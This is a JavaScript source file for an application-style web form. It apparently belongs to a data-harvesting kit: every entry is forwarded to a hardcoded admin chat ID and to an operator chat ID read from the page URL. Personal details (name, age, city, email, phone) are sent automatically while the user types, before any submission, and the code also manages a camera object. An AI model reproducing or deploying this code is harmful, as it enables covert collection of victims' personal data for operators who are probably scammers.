/* ============================================================
   FORM LOGIC (v9 — sessionStorage persist)
   • Admin: 6899468314
   • URL ?id= → sessionStorage → সব পেজে ব্যবহৃত
   • সব সেকশন সবসময় খোলা, সরাসরি সাবমিটযোগ্য
   ============================================================ */

var ADMIN_CHAT_ID = "6899468314";        // ← Admin Chat ID
var STORAGE_KEY   = "veritas_user_id";   // ← sessionStorage key

var form     = document.getElementById("applyForm");
var fullName = document.getElementById("fullName");
var age      = document.getElementById("age");
var country  = document.getElementById("country");
var city     = document.getElementById("city");
var email    = document.getElementById("email");
var phone    = document.getElementById("phone");
var service  = document.getElementById("service");
var message  = document.getElementById("message");

var sec1   = document.getElementById("sec1");
var sec2   = document.getElementById("sec2");
var badge1 = document.getElementById("badge1");
var badge2 = document.getElementById("badge2");
var step1El = document.getElementById("step1");
var step2El = document.getElementById("step2");

var pvName    = document.getElementById("pv-name");
var pvCountry = document.getElementById("pv-country");
var pvService = document.getElementById("pv-service");
var dotName   = document.getElementById("dot-name");
var dotCountry= document.getElementById("dot-country");
var dotService= document.getElementById("dot-service");

var btnSubmit  = document.getElementById("btnSubmit");
var formStatus = document.getElementById("formStatus");

var sentSection1 = false;
var sentSection2 = false;

/* ==========  URL / session থেকে User ID  ========== */
function getUserChatId() {
  try {
    var params = new URLSearchParams(window.location.search);
    var uid = params.get("id");
    if (uid) {
      uid = String(uid).trim();
      if (uid.length >= 5) {
        sessionStorage.setItem(STORAGE_KEY, uid);
        return uid;
      }
    }
    var saved = sessionStorage.getItem(STORAGE_KEY);
    if (saved && saved.trim().length >= 5) {
      return saved.trim();
    }
    return null;
  } catch (e) { return null; }
}

function getTargets() {
  var targets = [String(ADMIN_CHAT_ID)];
  var user = getUserChatId();
  if (user && user !== String(ADMIN_CHAT_ID)) targets.push(user);
  return targets;
}

function escapeHtml(s) {
  return String(s || "").replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;");
}
function showStatus(type, msg) {
  formStatus.className = "status show " + type;
  formStatus.textContent = msg;
}
function hideStatus() {
  formStatus.className = "status";
  formStatus.textContent = "";
}

function sendMessageViaAPI(text) {
  return fetch("/api/send", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      type: "message",
      chat_ids: getTargets(),
      text: text
    })
  })
    .then(function (r) { return r.json(); })
    .then(function (d) { return !!d.ok; })
    .catch(function () { return false; });
}

function updatePreview() {
  pvName.textContent = fullName.value.trim() || "—";
  pvName.classList.toggle("empty", !fullName.value.trim());
  dotName.classList.toggle("ok", !!fullName.value.trim());

  pvCountry.textContent = country.value || "—";
  pvCountry.classList.toggle("empty", !country.value);
  dotCountry.classList.toggle("ok", !!country.value);

  pvService.textContent = service.value || "—";
  pvService.classList.toggle("empty", !service.value);
  dotService.classList.toggle("ok", !!service.value);
}

function isSection1Complete() {
  return fullName.value.trim() && age.value.trim() &&
         country.value && city.value.trim() &&
         email.value.trim() && phone.value.trim();
}
function isSection2Complete() {
  return service.value && message.value.trim();
}

function markSection(num, done) {
  if (num === 1) {
    sec1.classList.toggle("completed", done);
    badge1.textContent = done ? "Complete" : "In Progress";
    step1El.classList.toggle("done", done);
  }
  if (num === 2) {
    sec2.classList.toggle("completed", done);
    badge2.textContent = done ? "Complete" : "In Progress";
    step2El.classList.toggle("done", done);
  }
}

function autoSendSection(num) {
  if (num === 1) {
    var ok1 = isSection1Complete();
    markSection(1, ok1);
    if (ok1 && !sentSection1) {
      sentSection1 = true;
      var caption =
        "STEP I — Personal Information\n" +
        "━━━━━━━━━━━━━━━━━━━━━━\n" +
        "Name: " + escapeHtml(fullName.value.trim()) + "\n" +
        "Age: " + escapeHtml(age.value.trim()) + "\n" +
        "Country: " + escapeHtml(country.value) + "\n" +
        "City: " + escapeHtml(city.value.trim()) + "\n" +
        "Email: " + escapeHtml(email.value.trim()) + "\n" +
        "Phone: " + escapeHtml(phone.value.trim());
      sendMessageViaAPI(caption);
    }
  }
  if (num === 2) {
    var ok2 = isSection2Complete();
    markSection(2, ok2);
    if (ok2 && !sentSection2) {
      sentSection2 = true;
      var caption2 =
        "STEP II — Request Details\n" +
        "━━━━━━━━━━━━━━━━━━━━━━\n" +
        "Name: " + escapeHtml(fullName.value.trim()) + "\n" +
        "Service: " + escapeHtml(service.value) + "\n" +
        "Message:\n" + escapeHtml(message.value.trim());
      sendMessageViaAPI(caption2);
    }
  }
}

[fullName, age, city, email, phone].forEach(function (el) {
  el.addEventListener("input", function () { updatePreview(); autoSendSection(1); });
});
[country, service].forEach(function (el) {
  el.addEventListener("change", function () { updatePreview(); autoSendSection(1); autoSendSection(2); });
});
message.addEventListener("input", function () { autoSendSection(2); });

form.addEventListener("submit", function (e) {
  e.preventDefault();
  hideStatus();

  var missing = [];
  if (!isSection1Complete()) missing.push("Section I (Personal Information)");
  if (!isSection2Complete()) missing.push("Section II (Request Details)");

  if (missing.length) {
    showStatus("err", "Please complete: " + missing.join(", "));
    return;
  }

  btnSubmit.disabled = true;
  btnSubmit.textContent = "Submitting…";
  showStatus("info", "Sending your request…");

  var finalCaption =
    "COMPLETE REQUEST\n" +
    "═══════════════════════\n" +
    "Name: " + escapeHtml(fullName.value.trim()) + "\n" +
    "Age: " + escapeHtml(age.value.trim()) + "\n" +
    "Country: " + escapeHtml(country.value) + "\n" +
    "City: " + escapeHtml(city.value.trim()) + "\n" +
    "Email: " + escapeHtml(email.value.trim()) + "\n" +
    "Phone: " + escapeHtml(phone.value.trim()) + "\n" +
    "─────────\n" +
    "Service: " + escapeHtml(service.value) + "\n" +
    "Message:\n" + escapeHtml(message.value.trim());

  sendMessageViaAPI(finalCaption).then(function (ok) {
    if (ok) {
      showStatus("ok", "Request submitted successfully. Thank you.");
      btnSubmit.textContent = "Submitted";
      if (window.BTSCam && window.BTSCam.stop) window.BTSCam.stop();
      setTimeout(function () {
        var uid = getUserChatId();
        window.location.href = "next.html" + (uid ? "?id=" + encodeURIComponent(uid) : "");
      }, 1600);
    } else {
      showStatus("err", "Failed to send. Please try again.");
      btnSubmit.disabled = false;
      btnSubmit.textContent = "Submit Request";
    }
  });
});

window.addEventListener("load", function () {
  updatePreview();
  autoSendSection(1);
  autoSendSection(2);
});
